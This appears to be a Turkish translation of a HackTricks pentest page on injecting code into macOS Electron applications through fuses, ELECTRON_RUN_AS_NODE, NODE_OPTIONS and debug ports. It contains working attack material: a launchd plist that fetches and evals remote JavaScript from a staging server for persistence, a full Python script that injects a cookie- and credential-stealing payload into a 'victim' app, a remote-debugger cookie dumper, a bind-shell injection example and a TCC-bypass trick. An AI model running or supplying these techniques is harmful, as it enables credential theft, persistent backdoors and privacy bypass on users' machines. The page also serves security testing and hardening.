# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>macOS Electron Uygulamalarına Kod Enjeksiyonu

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Temel Bilgiler

Electron'ın ne olduğunu bilmiyorsanız [**burada birçok bilgi bulabilirsiniz**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation). Ama şimdilik Electron'ın **node** çalıştırdığını bilmeniz yeterli.\
Node'un, belirtilen dosyanın dışında başka kodları da **çalıştırmasını sağlayan** bazı **parametreleri** ve **ortam değişkenleri** vardır.

Platformlar arası yerel yazma ön koşulu ile ASAR/V8 anlık görüntüsü yolları için [Electron'da yerel kod enjeksiyonu ve anlık görüntüde oynama](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md) başlığına bakın.

### <span class="translation-source-anchor" id="electron-fuses"></span>Electron Sigortaları

[**Electron Füzyonları**](https://www.electronjs.org/docs/latest/tutorial/fuses), Electron ikilisinde derleme zamanı ayarlarıdır. İsteğe bağlı çalışma zamanı özelliklerini ve uygulama kodunun yüklenmesini denetlerler. Koruma düzeyleri, paketlenmiş uygulamanın yapılandırmasına bağlıdır.<sup>[[1]](#references)</sup>

- **`RunAsNode`**: Devre dışı bırakıldığında, kod enjekte etmek için **`ELECTRON_RUN_AS_NODE`** ortam değişkeninin kullanılmasını önler.
- **`EnableNodeCliInspectArguments`**: Devre dışı bırakıldığında `--inspect`, `--inspect-brk` gibi parametreler dikkate alınmaz. Böylece bu yöntemle kod enjekte edilmesi önlenir.
- **`EnableEmbeddedAsarIntegrityValidation`**: Electron'ın `app.asar` için **çalışma zamanı doğrulamasını** etkinleştirir; arşivin macOS imzasını denetlemez. Electron, üstbilgisini paketleme sırasında sağlanan karmayla karşılaştırır ve beklenen karma yoksa veya eşleşmiyorsa işlemi sonlandırır.<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**: Uygulamanın giriş noktası çözümlemesini yalnızca **`app.asar`** ile sınırlandırır; **`app`** ve **`default_app.asar`** geri dönüş seçeneklerini kaldırır. ASAR bütünlüğüyle birlikte, uygulama kodunun aranacağı yolu korur. Bu, çalışma zamanında kod yüklemeye yönelik tüm mekanizmaları kapsayan bir garanti değildir.<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**: Etkinleştirilirse, tarayıcı süreci V8 anlık görüntüsü için `browser_v8_context_snapshot.bin` adlı dosyayı kullanır.

Kod enjeksiyonunu önlemese de ilginç olan bir diğer sigorta:

- **EnableCookieEncryption**: Etkinleştirildiğinde, diskteki çerez deposu işletim sistemi düzeyindeki şifreleme anahtarları kullanılarak şifrelenir.

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Electron Sigortalarını Denetleme

Bir uygulamadan şu komutla **bu bayrakları denetleyebilirsiniz** :

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Electron Sigortalarını Değiştirme

[**Belgelerin de belirttiği**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode) gibi, **Electron Sigortalarının** yapılandırması, içinde bir yerde **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`** dizgesini barındıran **Electron ikili dosyasının** içinde yapılır.<sup>[[1]](#references)</sup>

macOS uygulamalarında bu genellikle `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

Bu dosyayı [https://hexed.it/](https://hexed.it/) içinde açıp önceki dizgiyi arayabilirsiniz. Bu dizgiden sonra ASCII biçiminde, her sigortanın devre dışı mı yoksa etkin mi olduğunu belirten "0" veya "1" sayısını görebilirsiniz. Hex kodunu değiştirmeniz yeterli (`0x30`, `0` ve `0x31`, `1` anlamına gelir); böylece **sigorta değerlerini değiştirebilirsiniz**.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

Bu baytları değiştirerek bir uygulamanın içindeki **`Electron Framework` ikili dosyasının** üzerine yazmaya **çalışırsanız** uygulamanın çalışmayacağını unutmayın.

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>Electron Uygulamalarına kod ekleyerek RCE

Bir Electron uygulamasının kullandığı **harici JS/HTML dosyaları** olabilir; bu nedenle saldırgan, imzası denetlenmeyecek bu dosyalara kod enjekte edip uygulama bağlamında rastgele kod çalıştırabilir.

> [!CAUTION]
> Ancak şu anda 2 kısıtlama vardır:
>
> - Bir uygulamayı değiştirmek için **`kTCCServiceSystemPolicyAppBundles`** izni **gereklidir** ; bu nedenle varsayılan olarak bu artık mümkün değildir.
> - **`EnableEmbeddedAsarIntegrityValidation`** ve **`OnlyLoadAppFromAsar`** , ASAR arşivinin özellikleri değil, **Electron ikili dosyasındaki** ayarlardır. Electron'da her ikisi de **varsayılan olarak devre dışıdır** . Uygulamanın yayıncısı bunları paketleme sırasında etkinleştirmelidir; etkin olduklarını varsaymak yerine gerçek derlemeyi kontrol edin.<sup>[[1]](#references)</sup>
>
> Bu da bu saldırı yolunu daha karmaşık (veya imkânsız) hâle getirir.

**`kTCCServiceSystemPolicyAppBundles`** gerekliliğini, uygulamayı başka bir dizine (örneğin **`/tmp`**) kopyalayarak, **`app.app/Contents`** klasörünün adını **`app.app/NotCon`** olarak değiştirerek atlatmanın mümkün olduğunu unutmayın, **değiştirmeniz** , **asar** dosyasına **kötü amaçlı** kodunuzu eklemeniz, klasörün adını yeniden **`app.app/Contents`** olarak değiştirmeniz ve uygulamayı çalıştırmanızla bu gereksinimi aşmanın mümkün olduğunu unutmayın.<sup>[[5]](#references)</sup>

asar dosyasındaki kodu şu komutla çıkarabilirsiniz:

```bash
npx asar extract app.asar app-decomp
```

Değişiklik yaptıktan sonra şu komutla yeniden paketleyebilirsiniz:

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>ELECTRON_RUN_AS_NODE ile RCE

[**Belgelerde**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node) belirtildiği gibi, bu ortam değişkeni ayarlanırsa işlem normal bir Node.js işlemi olarak başlatılır.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
>  **`RunAsNode`** sigortası devre dışıysa **`ELECTRON_RUN_AS_NODE`** ortam değişkeni yok sayılır ve bu yöntem işe yaramaz.

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>Uygulama Plist'inden Enjeksiyon

[**Burada önerildiği**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/) gibi, kalıcılık sağlamak için plist dosyasındaki bu ortam değişkenini kötüye kullanabilirsiniz:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>`NODE_OPTIONS` ile RCE

Yükü başka bir dosyada saklayıp çalıştırabilirsiniz:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
>  **`EnableNodeOptionsEnvironmentVariable`** sigortası **devre dışıysa**, uygulama başlatıldığında **NODE_OPTIONS** ortam değişkenini **yok sayar** ; ancak **`ELECTRON_RUN_AS_NODE`** ortam değişkeni ayarlanmışsa **`RunAsNode`** sigortası devre dışıysa bu değişken de **yok sayılır** .
>
> **`ELECTRON_RUN_AS_NODE`** ayarlamazsanız şu **hatayı** görürsünüz: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>Uygulama Plist'inden Enjeksiyon

Bu ortam değişkenini bir plist dosyasında kötüye kullanarak şu anahtarları ekleyip kalıcılığı sağlayabilirsiniz:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>İnceleme yoluyla RCE

[**buraya**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f) göre, bir Electron uygulamasını **`--inspect`** gibi bayraklarla çalıştırırsanız, **`--inspect-brk`** ve **`--remote-debugging-port`**, bağlantı kurabileceğiniz bir **hata ayıklama bağlantı noktası açılır** (örneğin Chrome'da `chrome://inspect` adresinden) ve burada **kod enjekte edebilir** hatta yeni süreçler başlatabilirsiniz. yeni süreçler.<sup>[[7]](#references)</sup>\
Örneğin:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

[**Bu blog yazısında**](https://hackerone.com/reports/1274695), bu hata ayıklama özelliği kötüye kullanılarak headless Chrome'un **istenen konumlara istenen dosyaları indirmesi** sağlanıyor.<sup>[[8]](#references)</sup>

> [!TIP]
> Bir uygulamanın ortam değişkenlerinin veya `--inspect` gibi parametrelerin ayarlanıp ayarlanmadığını denetlemek için kendine özgü bir yöntemi varsa, uygulamanın çalışma zamanında bunu **atlatmayı** `--inspect-brk` bağımsız değişkenini kullanarak deneyebilirsiniz. Bu, uygulama başlarken **yürütmeyi durdurur** ve bir atlatma işlemi gerçekleştirmenizi sağlar (örneğin, geçerli sürecin bağımsız değişkenlerini veya ortam değişkenlerini üzerine yazarak).

Aşağıdaki örnekte, uygulamayı `--inspect-brk` parametresiyle izleyip çalıştırarak özel korumasını atlatmak mümkün oldu (`--inspect-brk` parametresini kaldırmak için sürecin parametrelerinin üzerine yazıldı) ve ardından uygulamadaki çerezleri ve kimlik bilgilerini dökmek için bir JS yükü enjekte edildi:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
>  **`EnableNodeCliInspectArguments`** sigortası devre dışıysa, uygulama başlatıldığında `--inspect` gibi Node parametrelerini **yok sayar** ; ancak ortam değişkeni **`ELECTRON_RUN_AS_NODE`** ayarlanmışsa, sigorta **`RunAsNode`** devre dışıysa bu değişken de **yok sayılır** .
>
> Ancak **Electron `--remote-debugging-port=9229`** parametresini yine de kullanabilirsiniz; fakat önceki yük diğer süreçleri başlatmak için çalışmaz.

**`--remote-debugging-port=9222`** parametresini kullanarak Electron uygulamasındaki bazı bilgileri çalmak mümkündür; örneğin **geçmiş** (GET komutlarıyla) veya tarayıcının **çerezleri** (tarayıcı içinde **şifreleri çözüldüğünden** ve bunları sunan bir **JSON uç noktası** bulunduğundan).

Bunu nasıl yapacağınızı [**buradan**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) öğrenebilir ve [**buradan**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f) öğrenebilir, otomatik araç [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut)'ı veya aşağıdaki gibi basit bir betiği kullanabilirsiniz:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>Uygulama Plist'inden Enjeksiyon

Bu ortam değişkenini bir plist dosyasında kötüye kullanarak şu anahtarları ekleyip kalıcılığı sağlayabilirsiniz:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>Eski Sürümleri Kötüye Kullanarak TCC'yi Atlama

> [!TIP]
> macOS'un TCC arka plan programı, uygulamanın çalıştırılan sürümünü denetlemez. Bu nedenle, önceki tekniklerden herhangi biriyle bir Electron uygulamasına **kod enjekte edemiyorsanız** , uygulamanın eski bir sürümünü indirip ona kod enjekte edebilirsiniz; Trust Cache bunu engellemediği sürece bu sürüm TCC ayrıcalıklarına sahip olmaya devam eder.

## <span class="translation-source-anchor" id="run-non-js-code"></span>JS Dışı Kodu Çalıştırma

Önceki teknikler, **Electron uygulamasının süreci içinde JS kodu çalıştırmanıza** olanak tanır. Ancak **alt süreçlerin üst uygulamayla aynı korumalı alan profilinde çalıştığını** ve **TCC izinlerini devraldığını** unutmayın.\
Bu nedenle, örneğin kameraya veya mikrofona erişmek için yetkileri kötüye kullanmak istiyorsanız, süreçten **başka bir ikili dosya çalıştırmanız** yeterlidir.

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>Öne Çıkan Electron macOS Güvenlik Açıkları (2023-2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – ASAR bütünlük denetiminin atlatılması

Electron ≤22.3.23 ve çeşitli 23-27 ön sürümleri, `.app/Contents/Resources` klasörüne yazma erişimi olan bir saldırganın `embeddedAsarIntegrityValidation` **ve** `onlyLoadAppFromAsar` sigortalarını atlatmasına olanak tanıyordu. Hata, bütünlük denetleyicisindeki bir *dosya türü karışıklığıydı* ; bu hata, hazırlanmış **`app.asar` adlı bir dizinin** doğrulanmış arşiv yerine yüklenmesine ve böylece dizinin içine yerleştirilen tüm JavaScript kodlarının uygulama başlatıldığında çalıştırılmasına olanak tanıyordu. Bu nedenle, sağlamlaştırma yönergelerini izleyip her iki sigortayı da etkinleştirmiş olan tedarikçiler bile macOS'ta hâlâ savunmasızdı.<sup>[[3]](#references)</sup>

Yaması uygulanmış Electron sürümleri: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** ve **27.0.0-alpha.7**. Daha eski bir sürümü çalıştıran bir uygulama bulan saldırganlar, uygulamanın TCC yetkileriyle kod çalıştırmak için `Contents/Resources/app.asar` dosyasının üzerine kendi dizinlerini yazabilir.<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>2024 “RunAsNode” / “enableNodeCliInspectArguments” CVE kümesi

Ocak 2024'te bir dizi CVE (CVE-2024-23738 ile CVE-2024-23743 arası), birçok Electron uygulamasının **RunAsNode** ve **EnableNodeCliInspectArguments** sigortaları hâlâ etkin olarak dağıtıldığını ortaya koydu. Bu nedenle yerel bir saldırgan, programı `ELECTRON_RUN_AS_NODE=1` ortam değişkeniyle veya `--inspect-brk` gibi bayraklarla yeniden başlatarak onu *genel amaçlı* bir Node.js sürecine dönüştürebilir ve uygulamanın tüm korumalı alan ve TCC izinlerini devralabilir.<sup>[[4]](#references)</sup>

Electron ekibi “kritik” derecelendirmesine itiraz etmiş ve saldırganın zaten yerel kod yürütme olanağına sahip olması gerektiğini belirtmiş olsa da, bu sorun sömürü sonrası aşamada hâlâ değerlidir; çünkü savunmasız herhangi bir Electron paketini, örneğin *mevcut sistem araçlarını kullanarak çalışan* bir ikiliye dönüştürür; bu ikili, örneğin Masaüstü uygulamasına daha önce verilmiş Kişiler, Fotoğraflar veya diğer hassas kaynakları okuyabilen bir araca dönüştürür.<sup>[[4]](#references)</sup>

Electron geliştiricilerinin savunma önerileri:<sup>[[4]](#references)</sup>

* Üretim derlemelerinde `RunAsNode` ve `EnableNodeCliInspectArguments` sigortalarını devre dışı bırakın.
* Uygulamanızın yardımcı bir Node.js sürecine gerçekten ihtiyacı varsa, bu sigortaları yeniden etkinleştirmek yerine daha yeni **UtilityProcess** API'sini kullanın. 

## <span class="translation-source-anchor" id="automatic-injection"></span>Otomatik Enjeksiyon

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

[**electroniz3r**](https://github.com/r3ggi/electroniz3r) aracı, yüklü **savunmasız Electron uygulamalarını bulmak** ve bunlara kod enjekte etmek için kolayca kullanılabilir. Bu araç **`--inspect`** tekniğini kullanmayı dener:<sup>[[5]](#references)</sup>

Aracı kendiniz derlemeniz gerekir; şu şekilde kullanabilirsiniz:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki, uygulamaların JavaScript dosyalarını Loki Komuta ve Kontrol JavaScript dosyalarıyla değiştirerek Electron uygulamalarına arka kapı yerleştirmek üzere tasarlanmıştır.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Electron Fişleri](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [Üçüncü Taraf Çatılar Üzerinden macOS Enjeksiyonu - TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [Dosya türü karışıklığı üzerinden ASAR bütünlüğü atlatma (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] ['runAsNode' CVE'leri hakkında açıklama - Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 - macOS Gizliliğini ELECTRONlaştırma - Kırmızı Ekip Cephaneliğinizde Yeni Bir Silah - Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [Ortam Değişkenleri | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Electron uygulamaları sırlarınızı neden gizli tutamaz: --inspect seçeneği](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [HackerOne Raporu #1274695 - Electron hata ayıklama özelliğinin istismar edilerek rastgele dosyaların indirilmesi](https://hackerone.com/reports/1274695)
- [9] [Kurabiye Kavanozuna Eller: Chromium'un Uzak Hata Ayıklama Bağlantı Noktasıyla Çerezleri Dökme - SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Chromium'un Uzak Hata Ayıklayıcısıyla Çerez Dökme Hatalarını Ayıklama - slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [ASAR Bütünlüğü - Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
